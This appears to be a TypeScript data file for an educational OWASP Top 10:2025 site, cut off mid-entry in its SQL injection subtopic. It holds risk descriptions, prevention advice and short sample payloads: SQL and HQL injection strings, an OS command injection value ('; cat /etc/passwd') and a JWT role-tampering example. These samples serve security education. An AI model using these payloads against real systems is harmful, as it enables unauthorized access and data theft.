export type OwaspChangeDirection = "same" | "up" | "down" | "new" | "merged";

export interface OwaspSubTopic {
  slug: string;
  title: string;
  badge: string;
  whatIsIt: string;
  examples?: string[];
  codeBlock?: string;
  codeBlocks?: { label: string; code: string }[];
  variants?: string[];
  attackSteps: string[];
  attackMethods?: string[];
  impact: string[];
  prevention: string[];
  tools?: string[];
}

export interface OwaspWebRisk {
  rank: number;
  code: string;
  slug: string;
  title: string;
  oneLine: string;
  mainFix: string;
  prevalence:
    | "Very High"
    | "High"
    | "Growing"
    | "Medium-High"
    | "Medium"
    | "Moderate–High"
    | "Moderate";
  severity: "Critical" | "High" | "Medium–High";
  cweCount: string;
  notableCwes: string[];
  notableCves: string[];
  changeFrom2021: string;
  changeDirection: OwaspChangeDirection;
  whatIsIt: string;
  whatsNew2025: string;
  examples?: string[];
  attackCodeBlocks?: { label: string; code: string }[];
  tools?: string[];
  commonAttacks: { name: string; detail: string }[];
  impacts: string[];
  prevention: string[];
  subTopics: OwaspSubTopic[];
  relatedGlossarySlugs: string[];
  hasFullUserNotes: boolean;
}

export interface OwaspFamilyItem {
  project: string;
  focusArea: string;
  href?: string;
  status: "Available" | "Hub Summary" | "Roadmap Reference";
}

export interface OwaspComparisonRow {
  owasp2021: string;
  movement: string;
  movementTone: "green" | "orange" | "yellow";
  owasp2025: string;
  targetSlug?: string;
  whyChanged: string;
}

export const OWASP_2025_STATS = [
  { label: "Applications Analysed", value: "2.8M+", note: "Global 2025 dataset" },
  { label: "CVEs Examined", value: "175,000+", note: "Real-world vulnerabilities" },
  { label: "CWEs Analysed", value: "589", note: "Root weakness classes" },
  { label: "CWEs Mapped", value: "248", note: "Into A01–A10 categories" },
];

export const OWASP_TIMELINE_FACTS = {
  founded: "2001",
  firstTop10: "2003",
  edition: "8th Edition (2025)",
  cadence: "2017 → 2021 → 2025",
};

export const OWASP_FAMILY_LISTS: OwaspFamilyItem[] = [
  {
    project: "Web Top 10",
    focusArea: "Traditional web applications",
    href: "/owasp/web",
    status: "Available",
  },
  {
    project: "API Top 10",
    focusArea: "API vulnerabilities",
    href: "/owasp/api",
    status: "Available",
  },
  {
    project: "LLM Top 10",
    focusArea: "AI / LLM application risks",
    href: "/owasp/llm",
    status: "Available",
  },
  {
    project: "Mobile Top 10",
    focusArea: "Android / iOS apps",
    href: "/owasp/mobile",
    status: "Available",
  },
  {
    project: "IoT Top 10",
    focusArea: "Connected devices",
    status: "Roadmap Reference",
  },
  {
    project: "Kubernetes Top 10",
    focusArea: "Container orchestration",
    status: "Roadmap Reference",
  },
  {
    project: "CI/CD Top 10",
    focusArea: "DevSecOps pipelines",
    status: "Roadmap Reference",
  },
];

export const OWASP_2021_VS_2025: OwaspComparisonRow[] = [
  {
    owasp2021: "A01 Broken Access Control",
    movement: "→ Same (#1)",
    movementTone: "green",
    owasp2025: "A01 Broken Access Control",
    targetSlug: "a01",
    whyChanged:
      "Still the most exploited; authorization remains weak in APIs and cloud apps.",
  },
  {
    owasp2021: "A02 Cryptographic Failures",
    movement: "↓ (#2 → #4)",
    movementTone: "orange",
    owasp2025: "A04 Cryptographic Failures",
    targetSlug: "a04",
    whyChanged: "Important, but better frameworks reduced common mistakes.",
  },
  {
    owasp2021: "A03 Injection",
    movement: "↓ (#3 → #5)",
    movementTone: "orange",
    owasp2025: "A05 Injection",
    targetSlug: "a05",
    whyChanged:
      "ORMs, prepared statements, and safer frameworks lowered frequency.",
  },
  {
    owasp2021: "A04 Insecure Design",
    movement: "↓ (#4 → #6)",
    movementTone: "orange",
    owasp2025: "A06 Insecure Design",
    targetSlug: "a06",
    whyChanged: "Awareness improved, but it remains a root architectural issue.",
  },
  {
    owasp2021: "A05 Security Misconfiguration",
    movement: "↑ (#5 → #2)",
    movementTone: "green",
    owasp2025: "A02 Security Misconfiguration",
    targetSlug: "a02",
    whyChanged:
      "Cloud, containers, and DevOps massively increased config complexity.",
  },
  {
    owasp2021: "A06 Vulnerable and Outdated Components",
    movement: "↑ (#6 → #3 NEW)",
    movementTone: "green",
    owasp2025: "A03 Software Supply Chain Failures",
    targetSlug: "a03",
    whyChanged:
      "Expanded from old libraries to dependency poisoning, CI/CD attacks, and malicious packages.",
  },
  {
    owasp2021: "A07 Identification and Authentication Failures",
    movement: "→ Same (#7)",
    movementTone: "green",
    owasp2025: "A07 Authentication Failures",
    targetSlug: "a07",
    whyChanged: "Scope narrowed and naming simplified for clarity.",
  },
  {
    owasp2021: "A08 Software and Data Integrity Failures",
    movement: "→ Same (#8)",
    movementTone: "green",
    owasp2025: "A08 Software or Data Integrity Failures",
    targetSlug: "a08",
    whyChanged: "Same core concern with broader focus on code and data trust.",
  },
  {
    owasp2021: "A09 Security Logging and Monitoring Failures",
    movement: "→ Same (#9)",
    movementTone: "green",
    owasp2025: "A09 Security Logging and Alerting Failures",
    targetSlug: "a09",
    whyChanged:
      "Detection speed matters; passive logging alone is not enough anymore.",
  },
  {
    owasp2021: "A10 Server-Side Request Forgery (SSRF)",
    movement: "Merged → A01",
    movementTone: "yellow",
    owasp2025: "Merged into A01 Broken Access Control",
    targetSlug: "a01",
    whyChanged:
      "SSRF often stems from weak internal trust boundaries and access controls.",
  },
  {
    owasp2021: "— (Not a separate category in 2021)",
    movement: "NEW (#10)",
    movementTone: "green",
    owasp2025: "A10 Mishandling of Exceptional Conditions",
    targetSlug: "a10",
    whyChanged:
      "Modern apps fail often; unsafe error handling causes data leaks and fail-open instability.",
  },
];

export const OWASP_WEB_2025_RISKS: OwaspWebRisk[] = [
  {
    rank: 1,
    code: "A01",
    slug: "a01",
    title: "Broken Access Control",
    oneLine:
      "Users can act outside their permissions. SSRF is now part of this category.",
    mainFix:
      "Deny by default. Check permissions on the server for every request.",
    prevalence: "Very High",
    severity: "Critical",
    cweCount: "40",
    notableCwes: [
      "CWE-200 (Exposure of Sensitive Info to Unauthorized Actor)",
      "CWE-201 (Sensitive Info Exposure Through Sent Data)",
      "CWE-352 (Cross-Site Request Forgery — CSRF)",
      "CWE-639 (Insecure Direct Object Reference — IDOR)",
      "CWE-918 (Server-Side Request Forgery — SSRF)",
    ],
    notableCves: [
      "32,654 mapped CVEs across 1,839,701 occurrences (3.74% avg / 20.15% max incidence)",
      "CVE-2023-22515 (Atlassian Confluence Broken Access Control) & Cloud Metadata SSRF",
    ],
    changeFrom2021: "Remained #1 · Merged A10 SSRF into A01",
    changeDirection: "merged",
    whatIsIt:
      "Access control enforces policy so users cannot act outside their intended permissions. Failures occur in 100% of tested web apps in some form—allowing attackers to read other users' data, tamper with URLs/APIs, forge requests via CSRF/SSRF, or bypass front-end checks.",
    whatsNew2025:
      "Remains #1 with the highest occurrence count (1.83M+) and second-highest CVEs (32,654)—absorbing SSRF (CWE-918) alongside CSRF (CWE-352) and IDOR.",
    attackCodeBlocks: [
      {
        label: "Scenario #1 — Unverified Account Parameter",
        code: `pstmt.setString(1, request.getParameter("acct"));\n// Attacker swaps URL:\nhttps://example.com/app/accountInfo?acct=notmyacct`,
      },
      {
        label: "Scenario #2–#3 — Force Browsing Past JS Checks",
        code: `# Hidden in front-end JS, still reachable directly:\n$ curl https://example.com/app/admin_getappInfo`,
      },
    ],
    commonAttacks: [
      {
        name: "IDOR & Parameter Tampering",
        detail:
          "Modifying `acct`, `user_id`, or `/api/orders/500` in URLs, hidden form fields, or JSON requests to read or edit another user's records.",
      },
      {
        name: "Force Browsing & Client-Side Only Checks",
        detail:
          "Calling `/admin_getappInfo` directly with `curl` when authorization only runs in frontend JavaScript or an API omits POST/PUT/DELETE checks.",
      },
      {
        name: "Metadata & Token Manipulation (JWT / Cookie / CORS)",
        detail:
          "Replaying or tampering with JWTs/cookies for privilege escalation, or abusing permissive CORS policies from untrusted origins.",
      },
      {
        name: "SSRF — Server-Side Request Forgery",
        detail:
          "Abusing URL-fetching or webhook features so the server makes unauthorized requests to localhost, internal services, or cloud metadata endpoints.",
      },
    ],
    impacts: [
      "Unauthorized data disclosure across customer or student accounts",
      "Modification or deletion of records via unauthenticated API endpoints",
      "Account takeover & privilege escalation (horizontal or admin)",
      "Internal service discovery and cloud IAM credential theft (via SSRF)",
    ],
    prevention: [
      "Deny by default on all routes except explicitly public resources—enforced only in trusted server-side code or serverless APIs.",
      "Implement one reusable access-control mechanism, enforce record ownership on models, and minimize CORS origins.",
      "Disable directory listing and remove `.git` metadata or backup files from web roots.",
      "Invalidate stateful sessions on logout, keep JWTs short-lived (with OAuth refresh-token revocation), rate-limit APIs, log/alert repeated failures, and test access rules in QA unit/integration tests.",
    ],
    subTopics: [
      {
        slug: "idor",
        title: "IDOR (Insecure Direct Object Reference)",
        badge: "Core A01 Attack",
        whatIsIt:
          "Insecure Direct Object Reference is an access control vulnerability where an application exposes a direct reference to an object (such as user_id, invoice_id, file_id) and does not properly enforce authorisation before granting access.",
        examples: [
          "URL parameters (/profile?id=101)",
          "API requests (/api/orders/500)",
          "Hidden form fields",
          "JSON body parameters",
        ],
        attackSteps: [
          "Change object identifiers in URL parameters (/profile?id=101), API requests (/api/orders/500), hidden form fields, or JSON body parameters.",
          "Enumerate predictable IDs sequentially (100 → 101 → 102) using manual requests or Intruder automation.",
          "Access or modify other users' private invoices, documents, or profile records when the server skips ownership validation.",
        ],
        impact: [
          "Unauthorized data disclosure",
          "Unauthorized data modification",
          "Privilege escalation",
          "Horizontal privilege escalation (user → another user)",
          "Vertical privilege escalation (user → admin, if badly designed)",
        ],
        prevention: [
          "Enforce authorisation checks on every request (server-side).",
          "Validate ownership and access rights before returning or modifying objects.",
          "Apply least privilege across every role.",
          "Avoid predictable sequential IDs (use UUIDs as defence-in-depth only—never as the sole fix).",
        ],
      },
      {
        slug: "ssrf",
        title: "SSRF (Server-Side Request Forgery)",
        badge: "Merged into A01 in 2025",
        whatIsIt:
          "When an application fetches a user-supplied URL without proper restrictions, allowing attackers to force the server to make arbitrary requests across internal networks or cloud metadata.",
        examples: [
          "Profile avatar / image URL import endpoints",
          "Webhook callback URL testers",
          "Server-side PDF / link-preview generators",
        ],
        attackSteps: [
          "Supply malicious URLs in parameters meant for external images, webhooks, or previews.",
          "Target internal services, loopback addresses (localhost / 127.0.0.1), or cloud metadata services (169.254.169.254).",
          "Abuse URL-fetching features and redirect chains to bypass naive host filters.",
        ],
        impact: [
          "Internal service discovery behind the firewall",
          "Sensitive data exposure from private microservices",
          "Cloud credential theft (IAM tokens via metadata endpoints)",
          "Infrastructure pivoting into internal admin consoles",
          "Possible Remote Code Execution (RCE) on internal hosts",
        ],
        prevention: [
          "Allowlist explicitly trusted external domains.",
          "Block internal, loopback, and private IP ranges after DNS resolution.",
          "Disable unnecessary URL fetching features.",
          "Validate HTTP redirects and DNS resolution (prevent DNS rebinding).",
          "Apply strict outbound network egress restrictions on fetch workers.",
        ],
      },
    ],
    relatedGlossarySlugs: ["broken-access-control", "bola-idor", "ssrf", "bfla"],
    hasFullUserNotes: true,
  },
  {
    rank: 2,
    code: "A02",
    slug: "a02",
    title: "Security Misconfiguration",
    oneLine:
      "Insecure defaults, debug mode on, open admin panels, unused features left running.",
    mainFix:
      "Harden and automate configuration. Turn off what you do not use.",
    prevalence: "High",
    severity: "High",
    cweCount: "16",
    notableCwes: [
      "CWE-16 (Configuration)",
      "CWE-611 (Improper Restriction of XML External Entity Reference — XXE)",
      "CWE-209 (Verbose Error / Debug Stack Traces)",
      "CWE-260 (Password in Configuration File)",
    ],
    notableCves: [
      "1,375 mapped CVEs across 719,084 occurrences (3.00% avg / 27.70% max incidence)",
      "Exposed cloud buckets, default admin consoles & XXE parser misconfigurations",
    ],
    changeFrom2021: "Rose #5 → #2 (Biggest Riser in 2025)",
    changeDirection: "up",
    whatIsIt:
      "Improper or insecure system, server, framework, or cloud configuration—such as default accounts, sample apps left in production, unnecessary ports/features, verbose stack traces, missing security headers, or open cloud storage permissions.",
    whatsNew2025:
      "Found in 100% of tested apps (719k+ occurrences, 16 mapped CWEs including CWE-16 and CWE-611 XXE) as modern cloud and software stacks grew far more configurable.",
    commonAttacks: [
      {
        name: "Default Credentials & Sample Apps",
        detail: "Attacking unremoved sample admin consoles with unchanged default vendor logins.",
      },
      {
        name: "Directory Listing & Source Disclosure",
        detail: "Downloading exposed compiled classes or backups from web roots to reverse-engineer code.",
      },
      {
        name: "Cloud Bucket Exposure",
        detail: "Reading public S3/cloud storage objects left open by CSP default sharing rules.",
      },
      {
        name: "Verbose Error / Stack Trace Leaks",
        detail: "Production crashes revealing component versions and internal stack frames to attackers.",
      },
      {
        name: "XML External Entity (XXE) & Open Ports",
        detail: "Insecure XML parser defaults (`CWE-611`) or exposed Redis/DB/Kubernetes management ports.",
      },
    ],
    impacts: [
      "Full system compromise",
      "Sensitive data leaks from cloud storage, backups, and debug traces",
      "Unauthorized administrative access",
      "Remote Code Execution (RCE) via sample apps or management panels",
    ],
    prevention: [
      "Automate repeatable environment hardening so Dev, QA, and Production share identical locked-down configs (with distinct credentials).",
      "Deploy a minimal platform—remove sample apps, default accounts, unused ports, features, and unnecessary backward-compatibility flags.",
      "Send HTTP security headers, intercept excessive error messages centrally, and review cloud storage permissions (S3 ACLs) on every update.",
      "Replace static keys in code/configs/pipelines with identity federation, short-lived credentials, or platform IAM roles, and verify configs continuously (at least annually).",
    ],
    subTopics: [
      {
        slug: "deprecated-interface",
        title: "Deprecated Interface",
        badge: "Legacy / Zombie Exposure",
        whatIsIt:
          "A deprecated interface is an old, unused, hidden, or legacy endpoint/API that remains accessible after updates, migrations, or version changes. These interfaces often lack modern security controls, bypass authentication/authorization checks, and expose sensitive functionality.",
        examples: [
          "Old API versions (/api/v1/)",
          "Hidden legacy admin routes",
          "Forgotten debug endpoints",
        ],
        codeBlock: `/api/v1/admin\n/old-login\n/debug-panel`,
        attackSteps: [
          "Discover hidden or legacy endpoints through directory brute-forcing, source code leaks, or stale API documentation.",
          "Access deprecated routes directly while modern WAF rules only guard v2/v3 endpoints.",
          "Exploit weaker or missing authentication/authorization checks to bypass modern protections.",
        ],
        attackMethods: [
          "Endpoint enumeration",
          "Forced browsing",
          "Parameter tampering",
        ],
        impact: [
          "Unauthorized access",
          "Sensitive data exposure",
          "Admin functionality abuse",
          "Authentication bypass",
          "Full application compromise",
          "Business logic abuse",
        ],
        prevention: [
          "Remove unused endpoints completely during migrations.",
          "Disable deprecated APIs at the gateway rather than leaving them online.",
          "Restrict admin and debug interfaces.",
          "Perform regular attack surface reviews and maintain an up-to-date API inventory.",
          "Enforce modern authentication on any legacy endpoints kept temporarily, and monitor hidden routes.",
        ],
      },
      {
        slug: "unnecessary-services",
        title: "Unnecessary Services",
        badge: "Attack Surface Bloat",
        whatIsIt:
          "Unnecessary services are features, network ports, APIs, or protocols running on an application or server that are not required for normal operation but remain enabled—expanding the external and internal attack surface.",
        examples: [
          "FTP enabled when not needed",
          "Telnet service active in plaintext",
          "Unused APIs or sample apps exposed",
          "Open admin panels and debug interfaces running",
        ],
        codeBlock: `21 → FTP\n23 → Telnet\n8080 → Admin Panel`,
        attackSteps: [
          "Scan hosts and containers for open ports and running network banners.",
          "Access open admin panels or exposed debug interfaces directly.",
          "Sniff or brute-force insecure cleartext protocols like FTP/Telnet or exploit unused APIs.",
        ],
        attackMethods: [
          "Port scanning",
          "Service enumeration",
          "Exploiting outdated services",
        ],
        impact: [
          "Unauthorized access",
          "Information disclosure",
          "Remote exploitation",
          "Increased attack surface",
          "Credential theft",
          "Full server compromise",
        ],
        prevention: [
          "Disable unused services and close non-essential ports at host firewall and cloud security group levels.",
          "Remove unnecessary sample features, close unused APIs, and restrict admin interfaces.",
          "Replace plaintext protocols with secure alternatives (SSH/SFTP instead of Telnet/FTP).",
          "Perform regular hardening reviews and monitor open ports continuously.",
        ],
      },
    ],
    relatedGlossarySlugs: [
      "security-misconfiguration",
      "attack-surface",
      "cors",
      "least-privilege",
    ],
    hasFullUserNotes: true,
  },
  {
    rank: 3,
    code: "A03",
    slug: "a03",
    title: "Software Supply Chain Failures",
    oneLine:
      "Vulnerable or malicious libraries, packages, build systems and updates. NEW in 2025.",
    mainFix:
      "Track dependencies, patch fast, verify sources, secure the CI/CD pipeline.",
    prevalence: "Growing",
    severity: "Critical",
    cweCount: "6",
    notableCwes: [
      "CWE-477 (Use of Obsolete Function)",
      "CWE-1104 (Use of Unmaintained Third-Party Components)",
      "CWE-1329 (Reliance on Component That is Not Updateable)",
      "CWE-1395 (Dependency on Vulnerable Third-Party Component)",
    ],
    notableCves: [
      "2019 SolarWinds (~18,000 orgs) & 2025 Bybit $1.5B conditional wallet backdoor",
      "2025 Shai-Hulud self-propagating npm worm (500+ package versions)",
      "CVE-2017-5638 (Struts 2) & CVE-2021-44228 (Log4Shell)",
    ],
    changeFrom2021: "NEW / Expanded (#6 Outdated Components → #3 in 2025)",
    changeDirection: "new",
    whatIsIt:
      "Breakdowns or compromises anywhere in how software is built, packaged, distributed, or updated—spanning direct & transitive dependencies, IDEs, repositories, containers, and CI/CD pipelines. Ranked #1 by 50% of the OWASP community survey with the highest average incidence rate (5.72%).",
    whatsNew2025:
      "Expanded beyond outdated components to cover full build/CI/CD pipeline security, developer workstations, SBOM tracking, and self-propagating package worms.",
    tools: ["OWASP Dependency-Track", "OWASP Dependency-Check", "OSV.dev", "retire.js"],
    commonAttacks: [
      {
        name: "Compromised Vendor Updates (SolarWinds / Bybit)",
        detail: "Malicious or conditional backdoors inserted inside trusted vendor builds and updates.",
      },
      {
        name: "Self-Propagating Package Worms (Shai-Hulud)",
        detail: "Malicious post-install scripts steal developer npm tokens and infect hundreds of downstream packages.",
      },
      {
        name: "Vulnerable & Unmaintained Libraries (Struts / Log4Shell)",
        detail: "Outdated direct or nested transitive dependencies running with full app privileges.",
      },
      {
        name: "Typosquatting & Weak CI/CD Pipelines",
        detail: "Lookalike packages (`recat`) or unhardened build pipelines without separation of duties or signed artifacts.",
      },
    ],
    impacts: [
      "Widespread downstream compromise across thousands of organizations",
      "Remote Code Execution (RCE) at app privilege level",
      "Harvested CI/CD secrets, npm tokens & source code theft",
      "Ransomware, cryptomining & persistent backdoors",
    ],
    prevention: [
      "Maintain a centralized Software Bill of Materials (SBOM) tracking both direct and nested transitive dependencies.",
      "Continuously scan client/server components with OWASP Dependency-Track, Dependency-Check, CVE/NVD & OSV.dev, and remove unused dependencies.",
      "Obtain packages only from official trusted sources over TLS, verify cryptographic signatures, and use staged/canary rollouts rather than updating all systems at once.",
      "Harden developer workstations (MFA), code repos (branch protection, no secrets), CI/CD pipelines (separation of duty, environment-scoped secrets, immutable signed builds), and track every supply-chain change.",
    ],
    subTopics: [
      {
        slug: "vulnerable-dependency",
        title: "Vulnerable Dependency",
        badge: "Known CVEs / SCA",
        whatIsIt:
          "A vulnerable dependency is an outdated, insecure, or compromised third-party library/package used by an application that contains known vulnerabilities (CVEs). Modern applications heavily rely on external libraries, and weaknesses in them can expose the entire system.",
        examples: [
          "Old npm packages",
          "Vulnerable Python libraries",
          "Outdated Java frameworks",
          "Insecure Docker images",
        ],
        attackSteps: [
          "Target outdated libraries with known CVEs.",
          "Exploit publicly disclosed vulnerabilities or insecure/malicious components.",
          "Use dependency scanning to discover weak third-party components in deployed stacks.",
          "Exploit old package versions or inject malicious code into dependencies.",
        ],
        impact: [
          "Remote Code Execution (RCE)",
          "Data breaches",
          "Full system compromise",
          "Supply chain attacks",
          "Credential theft",
          "Malware execution",
        ],
        prevention: [
          "Apply regular dependency updates and remove unused libraries.",
          "Use trusted packages only and lock package versions.",
          "Monitor CVEs continuously and perform Software Composition Analysis (SCA).",
          "Audit third-party dependencies regularly.",
        ],
      },
      {
        slug: "malicious-package",
        title: "Malicious Package",
        badge: "Typosquatting & Trojanized Code",
        whatIsIt:
          "A malicious package is a third-party library or dependency that contains hidden harmful code, intentionally published or compromised by attackers. Developers may install it thinking it is safe.",
        examples: [
          "Fake npm packages",
          "Compromised pip libraries",
          "Trojanized open-source tools",
        ],
        codeBlock: `recat   → fake package\nreact   → original package\n\nDevelopers install the fake one by mistake.`,
        attackSteps: [
          "Use typosquatting (similar package names like `recat` instead of `react`).",
          "Compromise popular libraries or maintainer accounts.",
          "Inject hidden install/postinstall scripts into dependencies and publish fake updates.",
        ],
        impact: [
          "Credential theft",
          "Backdoors in applications",
          "Remote Code Execution (RCE)",
          "Data exfiltration",
          "Large-scale supply chain compromise",
          "Malware installation",
        ],
        prevention: [
          "Verify package authenticity and review package maintainers.",
          "Use trusted repositories only.",
          "Lock package versions and hashes cleanly in lockfiles.",
          "Monitor dependency behaviour, audit dependencies regularly, and avoid unknown/unverified packages.",
        ],
      },
    ],
    relatedGlossarySlugs: ["supply-chain-attack", "vulnerability-cve", "sast-dast-sca", "devsecops"],
    hasFullUserNotes: true,
  },
  {
    rank: 4,
    code: "A04",
    slug: "a04",
    title: "Cryptographic Failures",
    oneLine:
      "Sensitive data not protected, or protected with weak encryption.",
    mainFix:
      "Encrypt in transit and at rest. Use strong algorithms and manage keys properly.",
    prevalence: "Medium-High",
    severity: "High",
    cweCount: "32",
    notableCwes: [
      "CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)",
      "CWE-331 (Insufficient Entropy)",
      "CWE-338 (Use of Cryptographically Weak PRNG)",
      "CWE-1241 (Use of Predictable Algorithm in Random Number Generator)",
    ],
    notableCves: [
      "2,185 mapped CVEs across 1,665,348 occurrences (3.80% avg / 13.77% max incidence)",
      "TLS downgrade cookie hijacking, padding oracle & fast/unsalted hash database leaks",
    ],
    changeFrom2021: "Moved #2 → #4 (Better framework defaults reduced mistakes)",
    changeDirection: "down",
    whatIsIt:
      "Failures related to missing encryption, weak algorithms, predictable random number generation (PRNG), reused keys/IVs, or leaking cryptographic keys—exposing passwords, card data, health records, and secrets in transit or at rest.",
    whatsNew2025:
      "Maps 32 CWEs with heavy real-world PRNG/entropy failures alongside outdated TLS, CBC padding oracles, deprecated hashes (`MD5`/`SHA1`), and Post-Quantum Cryptography (PQC) readiness.",
    examples: [
      "Weak password hashing (`MD5`, `SHA1`, fast unsalted hashes)",
      "Deprecated cipher modes (`ECB`, `CBC`, `PKCS #1 v1.5`)",
      "HTTP / FTP / STARTTLS plaintext transmission & missing HSTS",
      "Hardcoded keys in repos or weak/predictable PRNG seeds",
    ],
    commonAttacks: [
      {
        name: "HTTPS Downgrade & Cookie Theft",
        detail: "Intercepting or downgrading unencrypted traffic on public Wi-Fi to hijack session cookies or alter transfers.",
      },
      {
        name: "Unsalted / Fast Hash Cracking",
        detail: "Cracking stolen password DBs rapidly via rainbow tables and GPUs when weak hashes lack adaptive work factors.",
      },
      {
        name: "Weak PRNG & Reused IVs / Keys",
        detail: "Predicting tokens or recovering plaintext because IVs repeat under ECB/CBC or CSPRNGs are poorly seeded.",
      },
      {
        name: "Padding Oracle & Key Leakage",
        detail: "Exploiting crypto error responses or hardcoded repo secrets.",
      },
    ],
    impacts: [
      "Credential theft, session hijacking & financial manipulation",
      "Bulk database breaches & identity theft",
      "Compliance violations (PCI-DSS, GDPR, HIPAA)",
    ],
    prevention: [
      "Classify sensitive data, minimize retention (discard or tokenize/truncate per PCI-DSS), encrypt at rest, and disable CDN/server/Redis caching for sensitive responses.",
      "Enforce >= TLS 1.2 with Forward Secrecy (FS) + HSTS, drop CBC/ECB/PKCS#1 v1.5 and unencrypted FTP/STARTTLS/SMTP, and use authenticated encryption with unique IVs/CSPRNGs.",
      "Hash passwords with `Argon2`, `yescrypt`, `scrypt`, or `PBKDF2-HMAC-SHA-512`; store high-value keys in hardware/cloud HSMs and never hardcode secrets.",
      "Begin migrating high-risk systems toward Post-Quantum Cryptography (PQC) before 2030 (ENISA).",
    ],
    subTopics: [
      {
        slug: "weak-password-storage",
        title: "Weak Password Storage",
        badge: "Hashing & Salt Weakness",
        whatIsIt:
          "Weak password storage happens when applications store user passwords insecurely using plaintext storage, weak hashing algorithms, unsalted hashes, or reversible encryption—making passwords easy to steal and crack.",
        examples: [
          "Storing passwords directly in the database",
          "Using MD5 or SHA1 for hashing",
          "Using the same salt for all users",
        ],
        codeBlock: `MD5("password123")\n// Instant to crack with rainbow tables & GPUs`,
        attackSteps: [
          "Obtain leaked password databases.",
          "Crack weak hashes at massive speed using GPU tools (like Hashcat).",
          "Perform rainbow table attacks on unsalted hashes.",
          "Launch credential stuffing on other platforms and brute-force weak passwords.",
        ],
        impact: [
          "Account takeover",
          "Privilege escalation",
          "Corporate VPN compromise",
          "Identity theft",
          "Mass credential leaks",
          "Credential reuse attacks",
        ],
        prevention: [
          "Use strong adaptive hashing algorithms: `bcrypt`, `Argon2`, or `PBKDF2`.",
          "Generate unique cryptographic salts per user and avoid plaintext storage.",
          "Enable MFA, implement login rate limiting, and enforce strong password policies.",
        ],
      },
      {
        slug: "jwt-manipulation",
        title: "JWT Manipulation",
        badge: "Token Signing & Validation Flaw",
        whatIsIt:
          "JWT Manipulation happens when attackers tamper with JSON Web Tokens (JWTs) due to weak signing, poor validation, or insecure secret keys. Because JWT is used for authentication and authorisation, weak verification lets attackers forge or modify tokens.",
        examples: [
          "Weak signing secret keys",
          "Missing signature validation",
          "Accepting `alg:none` tokens",
          "Long-lived tokens without rotation",
        ],
        codeBlocks: [
          {
            label: "Original Payload",
            code: `{\n  "user": "raju",\n  "role": "user"\n}`,
          },
          {
            label: "Modified Payload (If validation is weak → attacker becomes admin)",
            code: `{\n  "user": "raju",\n  "role": "admin"\n}`,
          },
        ],
        attackSteps: [
          "Decode JWT payload and change role or user claims manually.",
          "Brute-force weak JWT signing secrets to sign forged admin tokens.",
          "Exploit `alg:none` misconfiguration so the backend accepts unsigned tokens.",
          "Modify roles/permissions inside the token payload.",
        ],
        impact: [
          "Authentication bypass",
          "Privilege escalation",
          "Admin account takeover",
          "Unauthorized API access",
          "Session hijacking",
          "Full application compromise",
        ],
        prevention: [
          "Use strong JWT secrets or asymmetric signing keys and always validate signatures server-side.",
          "Explicitly reject `alg:none` tokens.",
          "Use short token expiry, rotate secrets regularly, store tokens securely, and use refresh token mechanisms.",
        ],
      },
    ],
    relatedGlossarySlugs: ["cryptographic-failures", "jwt", "ssl-tls", "hashing"],
    hasFullUserNotes: true,
  },
  {
    rank: 5,
    code: "A05",
    slug: "a05",
    title: "Injection",
    oneLine:
      "Untrusted input is run as a command or query (SQL, OS command, XSS).",
    mainFix: "Prepared statements, input validation, output escaping.",
    prevalence: "High",
    severity: "Critical",
    cweCount: "37",
    notableCwes: [
      "CWE-79 (Cross-Site Scripting XSS — 30k+ CVEs)",
      "CWE-89 (SQL Injection — 14k+ CVEs)",
      "CWE-78 (OS Command Injection)",
      "CWE-943 (NoSQL Injection) & CWE-564 (ORM / Hibernate HQL Injection)",
    ],
    notableCves: [
      "62,445 mapped CVEs (highest CVE total in OWASP Top 10:2025) across 1,404,249 occurrences",
      "CVE-2023-34362 (MOVEit Transfer SQL Injection)",
    ],
    changeFrom2021: "Moved #3 → #5 (ORMs & parameterized queries lowered frequency)",
    changeDirection: "down",
    whatIsIt:
      "Untrusted user input is sent to an interpreter (database, browser, OS shell, ORM/HQL, LDAP, or EL/OGNL) without separation, parameterization, or escaping—causing the interpreter to execute attacker input as commands. (For LLM prompt interpreters, see OWASP LLM01:2025.)",
    whatsNew2025:
      "Tested in 100% of audited apps with 62,445 total CVEs across 37 mapped CWEs—from massive-frequency XSS (30k+ CVEs) to devastating SQLi (14k+ CVEs) and OS command execution.",
    examples: ["SQL & Hibernate HQL queries", "OS commands (`Runtime.exec`)", "Browser HTML/JS (XSS) & EL/OGNL"],
    attackCodeBlocks: [
      {
        label: "Scenario #1 — Vulnerable Dynamic SQL",
        code: `String query = "SELECT * FROM accounts WHERE custID='" + request.getParameter("id") + "'";\n// Payload: ?id=' OR '1'='1`,
      },
      {
        label: "Scenario #2 — Hibernate HQL Concatenation",
        code: `Query HQLQuery = session.createQuery("FROM accounts WHERE custID='" + reqId + "'");\n// Payload: ' OR custID IS NOT NULL OR custID='`,
      },
      {
        label: "Scenario #3 — OS Command Injection",
        code: `Runtime.getRuntime().exec("nslookup " + request.getParameter("domain"));\n// Payload: example.com; cat /etc/passwd`,
      },
    ],
    commonAttacks: [
      {
        name: "SQL & ORM / HQL Injection",
        detail: "Concatenating user inputs into SQL, stored procedures (`EXECUTE IMMEDIATE`), or ORM HQL queries.",
      },
      {
        name: "XSS (Cross-Site Scripting)",
        detail: "Executing attacker JavaScript inside victim browsers (30,000+ reported CVEs).",
      },
      {
        name: "OS Command Injection",
        detail: "Appending `; cat /etc/passwd` into unvalidated shell calls like `Runtime.exec`.",
      },
      {
        name: "NoSQL, LDAP & EL/OGNL Injection",
        detail: "Manipulating MongoDB operators, directory filters, or framework Expression Language.",
      },
    ],
    impacts: [
      "Database dump, alteration, or deletion & stored-procedure compromise",
      "Remote Code Execution (RCE) on backend servers",
      "Authentication bypass & admin session hijacking via XSS",
    ],
    prevention: [
      "Keep data strictly separate from commands: use safe APIs without an interpreter, parameterized interfaces, or ORMs cleanly (never concatenate SQL inside stored procedures).",
      "Apply positive server-side input validation across all parameters, headers, URLs, cookies, JSON, XML, and SOAP inputs (never pass user-controlled table/column names directly).",
      "Use context-aware escaping for residual dynamic output, CSP against XSS, and SAST / DAST / IAST fuzzing in CI/CD pipelines.",
    ],
    subTopics: [
      {
        slug: "sql-injection-login-bypass",
        title: "SQL Injection (Login Bypass)",
        badge: "Database Query Injection",
        whatIsIt:
          "SQL Injection happens when user input is directly inserted into SQL queries without proper validation or sanitisation, allowing attackers to manipulate database queries.",
        codeBlocks: [
          {
            label: "Vulnerable Query",
            code: `SELECT * FROM users WHERE username='$user' AND password='$pass';`,
          },
          {
            label: "Attack Payload & Resulting Query (Always True → Login Bypass)",
